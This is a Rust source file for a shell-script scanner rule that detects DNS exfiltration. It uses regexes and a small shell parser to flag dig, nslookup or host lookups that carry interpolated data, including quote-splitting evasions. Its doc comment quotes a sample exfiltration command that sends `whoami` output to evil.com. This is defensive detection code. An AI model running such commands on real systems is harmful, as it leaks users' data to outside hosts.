//! The `dns_exfil` rule: a DNS query that carries data in the queried name.
//!
//! `host` is also an English noun, an HTTP header and a flag name, so it needs the exfil shape
//! itself: an interpolation inside a domain (`host $(whoami).evil.com`) or a shell command
//! position (`; host $NAME`). A plain lookup of a user-entered name (`dig +short A ${name}`) has
//! no appended domain and does not match.

use regex::Regex;
use std::sync::LazyLock;

// The regex crate has no look-behind: `(?:^|[^-/\w])` stands for a word boundary not preceded by
// `-` or `/`, so `--host` and path-qualified names do not count.
macro_rules! domain_interpolated {
    () => {
        r#"(?:^|[^-/\w])(?:dig|nslookup|host)\s+(?:[-+@]\S*(?:\s+[^\s$"'-][^\s$]*)?\s+)*["']?[^\s"'$()]*\$(?:\{[^}\s]*\}|\([^\n]*?\)+|\w+)[\w-]*["']?\.[a-z]"#
    };
}
macro_rules! host_command_position {
    () => {
        r"[;&|]|\$\(|\b(?:do|then|else)\b"
    };
}
macro_rules! host_command_interpolated {
    () => {
        r#"\s*host\s+(?:[-+@]\S*(?:\s+[^\s$"'-][^\s$]*)?\s+)*["']?\$"#
    };
}

pub(super) const PATTERN: &str = concat!(
    "(?i)",
    domain_interpolated!(),
    "|(?:^|",
    host_command_position!(),
    ")",
    host_command_interpolated!()
);

/// The rule without its line-start alternative, for a line whose first word is an argument of the
/// command a backslash continues (`json_obj 2 \` then `  host "$(...)" \`). It can only clear a
/// finding, never add one.
static CONTINUED: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(concat!(
        "(?i)",
        domain_interpolated!(),
        "|(?:",
        host_command_position!(),
        ")",
        host_command_interpolated!()
    ))
    .expect("dns_exfil continued pattern compiles")
});

// Words that run their arguments as a command, so the next word may be one. A word missing here
// excuses an argument the rule flagged; a word added only withholds the excuse.
const TRANSPARENT_PREFIXES: &str = concat!(
    "sudo doas su runuser pkexec gosu su-exec env nohup nice ionice time timeout stdbuf chrt ",
    "taskset setsid unbuffer chronic exec command builtin eval xargs parallel watch strace ltrace ",
    "nsenter unshare bwrap chroot flock firejail proxychains proxychains4 torsocks busybox ssh ",
    "docker podman kubectl systemd-run caffeinate sh bash dash ash ksh zsh fish"
);
const ANSI_C_ESCAPES: &[(char, char)] = &[
    ('a', '\x07'),
    ('b', '\x08'),
    ('e', '\x1b'),
    ('E', '\x1b'),
    ('f', '\x0c'),
    ('n', '\n'),
    ('r', '\r'),
    ('t', '\t'),
    ('v', '\x0b'),
    ('\\', '\\'),
    ('\'', '\''),
    ('"', '"'),
    ('?', '?'),
];
const SHELL_KEYWORDS: &str = "if then else elif fi do done while until ! { } esac coproc";
static ASSIGNMENT_WORD: LazyLock<Regex> = LazyLock::new(|| {
    Regex::new(r"^[A-Za-z_][A-Za-z0-9_]*(?:\[[^\]]*\])?\+?=").expect("assignment pattern compiles")
});

fn listed(list: &str, word: &str) -> bool {
    list.split(' ').any(|item| item == word)
}

fn is_named_fd(word: &str) -> bool {
    let Some(inner) = word.strip_prefix('{').and_then(|s| s.strip_suffix('}')) else {
        return false;
    };
    let mut chars = inner.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    (first.is_ascii_alphabetic() || first == '_')
        && chars.all(|c| c.is_ascii_alphanumeric() || c == '_')
}

/// The words of the simple command a backslash-continued chain is building. Separators start a
/// new command; a redirect and its target are not words. `broken` marks what this reader does not
/// follow (a comment, a substitution inside double quotes), and every unsettled state answers
/// 'may be a command'.
struct Word {
    text: String,
    dynamic: bool,
}

#[derive(Default)]
struct ShellWords {
    words: Vec<Word>,
    word: String,
    in_word: bool,
    word_quoted: bool,
    word_dynamic: bool,
    quote: Option<char>,
    ansi_c_quote: bool,
    redirect: bool,
    broken: bool,
}

impl ShellWords {
    fn feed(&mut self, text: &str) {
        let chars: Vec<char> = text.chars().collect();
        let mut i = 0;
        while i < chars.len() && !self.broken {
            i = match self.quote {
                Some(quote) => self.quoted(&chars, i, quote),
                None => self.bare(&chars, i),
            };
        }
    }

    /// Whether the first word of `line`, continuing this chain, is an argument of a real command.
    fn next_word_is_argument(&self, line: &str) -> bool {
        if self.broken
            || self.quote.is_some()
            || self.redirect
            || (self.in_word && !line.starts_with(char::is_whitespace))
        {
            return false;
        }
        let current = self
            .in_word
            .then_some((self.word.as_str(), self.word_dynamic));
        self.words
            .iter()
            .map(|w| (w.text.as_str(), w.dynamic))
            .chain(current)
            .find(|&(w, dynamic)| {
                dynamic || !(ASSIGNMENT_WORD.is_match(w) || listed(SHELL_KEYWORDS, w))
            })
            .is_some_and(|(w, dynamic)| {
                !dynamic
                    && !listed(
                        TRANSPARENT_PREFIXES,
                        &w.rsplit('/').next().unwrap_or_default().to_lowercase(),
                    )
            })
    }

    fn add(&mut self, c: Option<char>) {
        self.word.extend(c);
        self.in_word = true;
    }

    fn end_word(&mut self) {
        if self.in_word && !self.redirect {
            self.words.push(Word {
                text: std::mem::take(&mut self.word),
                dynamic: self.word_dynamic,
            });
        } else if self.in_word {
            self.redirect = false; // that word was the redirect's target
        }
        self.word.clear();
        self.in_word = false;
        self.word_quoted = false;
        self.word_dynamic = false;
    }

    fn bare(&mut self, chars: &[char], i: usize) -> usize {
        let ch = chars[i];
        // `&>` redirects; a lone `&` ends the command.
        let redirect = matches!(ch, '<' | '>') || (ch == '&' && chars.get(i + 1) == Some(&'>'));
        match ch {
            '\\' => {
                self.add(chars.get(i + 1).copied());
                self.word_quoted = true;
                i + 2
            }
            '\'' | '"' => {
                self.quote = Some(ch);
                self.ansi_c_quote = false;
                self.in_word = true;
                self.word_quoted = true;
                i + 1
            }
            '$' if chars.get(i + 1) == Some(&'\'') => {
                self.quote = Some('\'');
                self.ansi_c_quote = true;
                self.in_word = true;
                self.word_quoted = true;
                i + 2
            }
            '$' => {
                self.word_dynamic = true;
                self.add(Some(ch));
                i + 1
            }
            ' ' | '\t' => {
                self.end_word();
                i + 1
            }
            // Bash does not continue a comment, so the chain ends here.
            '#' if !self.in_word => {
                self.broken = true;
                chars.len()
            }
            _ if redirect => {
                // An unquoted numeric (`2>`) or named (`{fd}>`) descriptor belongs to the redirect.
                let numeric = !self.word.is_empty() && self.word.chars().all(char::is_numeric);
                let named = !self.word_quoted && is_named_fd(&self.word);
                if !(numeric || named) {
                    self.end_word();
                }
                self.word.clear();
                self.in_word = false;
                self.word_quoted = false;
                self.word_dynamic = false;
                self.redirect = true;
                i + 1
                    + chars[i + 1..]
                        .iter()
                        .take_while(|c| "<>&|".contains(**c))
                        .count()
            }
            ';' | '&' | '|' | '(' | ')' | '`' => {
                self.words.clear();
                self.word.clear();
                self.in_word = false;
                self.word_quoted = false;
                self.word_dynamic = false;
                self.redirect = false;
                i + 1
            }
            _ => {
                self.add(Some(ch));
                i + 1
            }
        }
    }

    fn quoted(&mut self, chars: &[char], i: usize, quote: char) -> usize {
        let ch = chars[i];
        if ch == quote {
            self.quote = None;
            self.ansi_c_quote = false;
            return i + 1;
        }
        if self.ansi_c_quote && ch == '\\' {
            self.word_dynamic = true;
            if chars.get(i + 1) == Some(&'c') {
                return i + 3;
            }
            if let Some(decoded) = chars.get(i + 1).and_then(|c| {
                ANSI_C_ESCAPES
                    .iter()
                    .find_map(|&(k, v)| (k == *c).then_some(v))
            }) {
                self.add(Some(decoded));
            }
            return i + 2;
        }
        if quote == '"' && ch == '$' && chars.get(i + 1) == Some(&'{') {
            return self.quoted_brace_expansion(chars, i + 2);
        }
        if quote == '"' && (ch == '`' || (ch == '$' && chars.get(i + 1) == Some(&'('))) {
            self.broken = true;
            return chars.len();
        }
        if quote == '"' && ch == '$' {
            self.word_dynamic = true;
            self.add(Some(ch));
            return i + 1;
        }
        if quote == '"' && ch == '\\' {
            self.add(chars.get(i + 1).copied());
            return i + 2;
        }
        self.add(Some(ch));
        i + 1
    }

    /// Consumes a simple `"${...}"` expansion; fails closed if nested quotes or substitutions
    /// appear inside it, so benign `"${label:-text}"` stays parsed whilst `"${x:-"}"` fails closed.
    fn quoted_brace_expansion(&mut self, chars: &[char], mut i: usize) -> usize {
        self.in_word = true;
        self.word_dynamic = true;
        while i < chars.len() {
            match chars[i] {
                '}' => return i + 1,
                '"' | '\'' | '`' | '\\' | '$' | '{' => {
                    self.broken = true;
                    return chars.len();
                }
                _ => i += 1,
            }
        }
        self.broken = true;
        chars.len()
    }
}

fn char_after(s: &str, i: usize) -> usize {
    s[i..].chars().next().map_or(s.len(), |c| i + c.len_utf8())
}

fn is_argument_position(prefix: &str) -> bool {
    let mut words = ShellWords::default();
    words.feed(prefix);
    words.next_word_is_argument("x")
}

fn decode_radix_escape(s: &str, max_digits: usize, radix: u32) -> (Option<char>, usize) {
    let digits = s
        .as_bytes()
        .iter()
        .take(max_digits)
        .take_while(|b| (**b as char).is_digit(radix))
        .count();
    let ch = (digits > 0)
        .then(|| {
            u32::from_str_radix(&s[..digits], radix)
                .ok()
                .and_then(char::from_u32)
        })
        .flatten();
    (ch, digits)
}

fn decode_ansi_c_span(line: &str, start: usize) -> Option<(String, usize)> {
    let mut decoded = String::new();
    let mut i = start + 2;
    let bytes = line.as_bytes();
    while i < bytes.len() {
        if bytes[i] == b'\'' {
            return Some((decoded, i + 1));
        }
        if bytes[i] != b'\\' {
            let end = char_after(line, i);
            decoded.push_str(&line[i..end]);
            i = end;
            continue;
        }
        let esc = line[i + 1..].chars().next()?;
        let after_esc = i + 1 + esc.len_utf8();
        match esc {
            'x' | 'u' | 'U' => {
                let max = match esc {
                    'x' => 2,
                    'u' => 4,
                    _ => 8,
                };
                let (ch, used) = decode_radix_escape(&line[after_esc..], max, 16);
                if let Some(c) = ch {
                    decoded.push(c);
                }
                i = after_esc + used;
            }
            '0'..='7' => {
                let (ch, used) = decode_radix_escape(&line[i + 1..], 3, 8);
                if let Some(c) = ch {
                    decoded.push(c);
                }
                i = i + 1 + used;
            }
            'c' => {
                let ctrl = line[after_esc..].chars().next()?;
                decoded.push((ctrl as u32 & 0x1f) as u8 as char);
                i = after_esc + ctrl.len_utf8();
            }
            _ => {
                if let Some(c) = ANSI_C_ESCAPES
                    .iter()
                    .find_map(|&(k, v)| (k == esc).then_some(v))
                {
                    decoded.push(c);
                } else {
                    decoded.push('\\');
                    decoded.push(esc);
                }
                i = after_esc;
            }
        }
    }
    None
}

/// Normalises single-quoted spans for `dns_exfil` scanning: unwraps simple quote-concatenated
/// spans (e.g. `h'o'st`, `h$'\x6f'st`), blanks argument-position single-quoted strings containing
/// whitespace or `$`, leaves unquoted comments verbatim from `#` onward without further
/// normalisation, and preserves unclosed quote tails verbatim.
fn normalize_single_quotes_for_scan(line: &str) -> String {
    let bytes = line.as_bytes();
    let mut out = String::with_capacity(line.len());
    let mut i = 0;
    let mut at_word_start = true;
    while i < bytes.len() {
        match bytes[i] {
            b'#' if at_word_start => {
                out.push_str(&line[i..]);
                break;
            }
            b'\\' => {
                let end = char_after(line, (i + 1).min(bytes.len()));
                out.push_str(&line[i..end]);
                i = end;
                at_word_start = false;
            }
            b'"' => {
                let start = i;
                i += 1;
                while i < bytes.len() {
                    if bytes[i] == b'\\' {
                        i = char_after(line, (i + 1).min(bytes.len()));
                    } else if bytes[i] == b'"' {
                        i += 1;
                        break;
                    } else {
                        i += 1;
                    }
                }
                out.push_str(&line[start..i]);
                at_word_start = false;
            }
            b'$' if bytes.get(i + 1) == Some(&b'\'') => {
                let Some((decoded, end)) = decode_ansi_c_span(line, i) else {
                    out.push_str(&line[i..]);
                    break;
                };
                if !decoded.contains(char::is_whitespace) && !decoded.contains('$') {
                    out.push_str(&decoded);
                } else {
                    out.push_str(&line[i..end]);
                }
                i = end;
                at_word_start = false;
            }
            b'\'' => {
                let open = i;
                let Some(rel_close) = line[open + 1..].find('\'') else {
                    out.push_str(&line[open..]);
                    break;
                };
                let close = open + 1 + rel_close;
                let inner = &line[open + 1..close];
                if !inner.contains(char::is_whitespace) && !inner.contains('$') {
                    out.push_str(inner);
                } else if line[..open].ends_with(char::is_whitespace)
                    && is_argument_position(&line[..open])
                {
                    out.push_str("''");
                } else {
                    out.push_str(&line[open..=close]);
                }
                i = close + 1;
                at_word_start = false;
            }
            _ => {
                let end = char_after(line, i);
                let seg = &line[i..end];
                out.push_str(seg);
                at_word_start = seg.chars().next().is_some_and(|c| {
                    c.is_whitespace() || matches!(c, ';' | '&' | '|' | '(' | '<' | '>')
                });
                i = end;
            }
        }
    }
    out
}

pub(super) fn matches_line(regex: &Regex, line: &str, continued: bool) -> bool {
    let active = if continued { &*CONTINUED } else { regex };
    if !line.contains('\'') {
        return active.is_match(line);
    }
    let normalized = normalize_single_quotes_for_scan(line);
    active.is_match(&normalized)
}

/// For each line, whether its first word is an argument of the command that a backslash on the
/// line above continues.
pub(super) fn continued_argument_lines(lines: &[&str]) -> Vec<bool> {
    let mut words = ShellWords::default();
    let mut continued = false;
    lines
        .iter()
        .map(|line| {
            if !continued {
                words = ShellWords::default();
            }
            let argument = continued && words.next_word_is_argument(line);
            // An escaped `\\` at the end is not a continuation.
            continued = (line.len() - line.trim_end_matches('\\').len()) % 2 == 1;
            if continued {
                words.feed(&line[..line.len() - 1]);
            }
            argument
        })
        .collect()
}

#[cfg(test)]
mod tests;
